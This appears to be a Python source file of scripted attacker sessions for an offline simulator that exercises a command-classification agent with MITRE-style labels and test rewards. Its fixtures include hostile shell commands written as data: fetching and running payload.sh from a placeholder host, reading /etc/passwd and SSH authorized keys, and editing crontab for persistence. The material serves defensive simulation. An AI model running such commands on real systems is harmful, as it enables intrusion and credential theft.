"""Phase 11: scripted attacker personas for the offline simulator (D-108).

Everything here is synthetic and benign: hosts use the reserved ``example.invalid`` domain, nothing
is ever executed, and the text is already in ``section0-v1`` form (a test checks that every text is
a fixed point of the Phase 7 cleaning). Each step is one session snapshot: the cumulative command
text, the command count, the time since the session started, what the classifier reports, and the
controlled *test* reward for the action chosen at that step. Test rewards are arbitrary values for
exercising the update; they are not the Phase 12 reward.

The scripts are open-loop: the persona's next step does not depend on the agent's action.
"""
from __future__ import annotations

from dataclasses import dataclass, field
from typing import Mapping, Optional, Tuple

from ai_core.observations.features import LABELS
from ai_core.sessions.fullsession import RULE_ID

MODEL_VERSION = "simulated@sha256:0000000000000000"
RULE_SET_VERSION = "simulated-rules"
DEFAULT_SCORE = 0.02


@dataclass(frozen=True)
class ScriptedClassification:
    """What the classifier reports at a step. kind: model | rule | rule_uncertain | failed."""
    kind: str
    scores: Mapping[str, float] = field(default_factory=dict)   # model: unspecified labels get DEFAULT_SCORE
    labels: Tuple[str, ...] = ()                                 # rule: matched labels (never Harmless)


@dataclass(frozen=True)
class ScriptStep:
    elapsed_s: float
    command_count: int
    full_session: str
    classification: Optional[ScriptedClassification]   # None = not classified yet
    test_reward: float


@dataclass(frozen=True)
class Scenario:
    name: str
    description: str
    steps: Tuple[ScriptStep, ...]


def model(**scores: float) -> ScriptedClassification:
    return ScriptedClassification("model", {k.replace("_", " "): v for k, v in scores.items()})


def rule(*labels: str) -> ScriptedClassification:
    return ScriptedClassification("rule", labels=tuple(labels))


RULE_UNCERTAIN = ScriptedClassification("rule_uncertain")
FAILED = ScriptedClassification("failed")


def scripted_result(session_id: str, command_count: int, spec: ScriptedClassification,
                    classification_id: str) -> dict:
    """A classification-result v1.1 dict for a scripted step (schema-valid; a test checks it)."""
    base = {"schema_version": "1.1", "session_id": session_id, "classification_id": classification_id,
            "command_count_total": command_count, "commands_since_previous_classification": None,
            "input_policy": "cumulative_prefix", "threshold": None, "input_truncated": None, "model_version": None,
            "preprocessing_version": RULE_ID, "fallback_reason": None, "failure_category": None,
            "failure_detail": None, "rule_evidence": [], "rule_set_version": None, "latency_ms": 0.0}
    if spec.kind == "model":
        scores = {l: float(spec.scores.get(l, DEFAULT_SCORE)) for l in LABELS}
        labels = [l for l in LABELS if scores[l] >= 0.5]
        return {**base, "method": "distilbert", "status": "ok" if labels else "uncertain",
                "score_type": "model_probability", "scores": scores, "predicted_labels": labels, "threshold": 0.5,
                "input_truncated": False, "model_version": MODEL_VERSION}
    if spec.kind == "rule":
        labels = [l for l in LABELS if l in spec.labels]
        evidence = [{"rule_id": f"R-SIM-{i:03d}", "rule_version": 1, "label": l, "matched": "simulated"}
                    for i, l in enumerate(labels, start=1)]
        return {**base, "method": "rule_fallback", "status": "degraded", "score_type": "rule_score",
                "scores": {l: (1.0 if l in labels else 0.0) for l in LABELS}, "predicted_labels": labels,
                "fallback_reason": "model_runtime_missing", "rule_evidence": evidence,
                "rule_set_version": RULE_SET_VERSION}
    if spec.kind == "rule_uncertain":
        return {**base, "method": "rule_fallback", "status": "uncertain", "score_type": None, "scores": None,
                "predicted_labels": [], "fallback_reason": "model_runtime_missing",
                "rule_set_version": RULE_SET_VERSION}
    if spec.kind == "failed":
        return {**base, "method": "none", "status": "failed", "score_type": None, "scores": None,
                "predicted_labels": [], "fallback_reason": "model_runtime_missing",
                "failure_category": "fallback_unavailable", "failure_detail": "simulated"}
    raise ValueError(f"unknown scripted classification kind {spec.kind!r}")


_RECON = "uname -a whoami cat /proc/cpuinfo nproc free -m lscpu"
_DROP = "cd /tmp uname -a wget http//example.invalid/payload.sh chmod x payload.sh"
_PERSIST = "whoami ls -la cat /etc/passwd crontab -l crontab -e"
_OUTAGE = "uname -a id cat /proc/cpuinfo wget http//example.invalid/x.sh"

SCENARIOS: Tuple[Scenario, ...] = (
    Scenario("bot_recon_burst", "Automated reconnaissance burst; model results; no risky behaviour", (
        ScriptStep(2.0, 2, "uname -a whoami", model(Discovery=0.62, Harmless=0.91), 0.0),
        ScriptStep(4.0, 4, "uname -a whoami cat /proc/cpuinfo nproc", model(Discovery=0.88, Harmless=0.74), 0.5),
        ScriptStep(6.0, 6, _RECON, model(Discovery=0.96, Harmless=0.55), 0.5),
        ScriptStep(8.0, 7, _RECON + " exit", model(Discovery=0.97, Harmless=0.52), 0.0),
    )),
    Scenario("bot_dropper", "Automated download-and-run attempt; execution and evasion labels", (
        ScriptStep(1.5, 2, "cd /tmp uname -a", model(Discovery=0.70, Harmless=0.60), 0.0),
        ScriptStep(3.0, 4, _DROP, model(Execution=0.81, Discovery=0.77), 1.0),
        ScriptStep(4.0, 6, _DROP + " ./payload.sh rm -rf payload.sh",
                   model(Execution=0.93, Defense_Evasion=0.71, Discovery=0.80), -0.5),
        ScriptStep(5.0, 7, _DROP + " ./payload.sh rm -rf payload.sh exit",
                   model(Execution=0.93, Defense_Evasion=0.71, Discovery=0.80), 0.0),
    )),
    Scenario("interactive_persistence", "Slow interactive session reaching persistence; Harmless-only start", (
        ScriptStep(20.0, 1, "whoami", model(Harmless=0.97), 0.0),
        ScriptStep(75.0, 3, "whoami ls -la cat /etc/passwd", model(Discovery=0.83, Harmless=0.80), 0.5),
        ScriptStep(140.0, 5, _PERSIST, model(Persistence=0.78, Discovery=0.85), 1.0),
        ScriptStep(210.0, 7, _PERSIST + " cat /.ssh/authorizedkeys passwd",
                   model(Persistence=0.90, Discovery=0.86, Harmless=0.51), 1.0),
        ScriptStep(260.0, 8, _PERSIST + " cat /.ssh/authorizedkeys passwd exit",
                   model(Persistence=0.90, Discovery=0.86, Harmless=0.51), 0.0),
    )),
    Scenario("classifier_outage", "Rule fallback, no rule match, failure and no classification", (
        ScriptStep(3.0, 2, "uname -a id", None, 0.0),
        ScriptStep(6.0, 4, _OUTAGE, rule("Discovery", "Execution"), 0.5),
        ScriptStep(9.0, 5, _OUTAGE + " ls", RULE_UNCERTAIN, 0.0),
        ScriptStep(12.0, 6, _OUTAGE + " ls id", FAILED, -0.5),
        ScriptStep(15.0, 7, _OUTAGE + " ls id exit", rule("Discovery"), 0.0),
    )),
    Scenario("impact_attempt", "Other, then Impact labels with a confident Harmless co-label", (
        ScriptStep(2.0, 1, "echo hello", model(Other=0.66, Harmless=0.70), 0.0),
        ScriptStep(5.0, 3, "echo hello nproc top", model(Discovery=0.60, Impact=0.72, Harmless=0.55), 0.5),
        ScriptStep(8.0, 5, "echo hello nproc top pkill -f miner", model(Impact=0.88, Discovery=0.62), 1.0),
        ScriptStep(9.0, 6, "echo hello nproc top pkill -f miner exit", model(Impact=0.88, Discovery=0.62), 0.0),
    )),
)
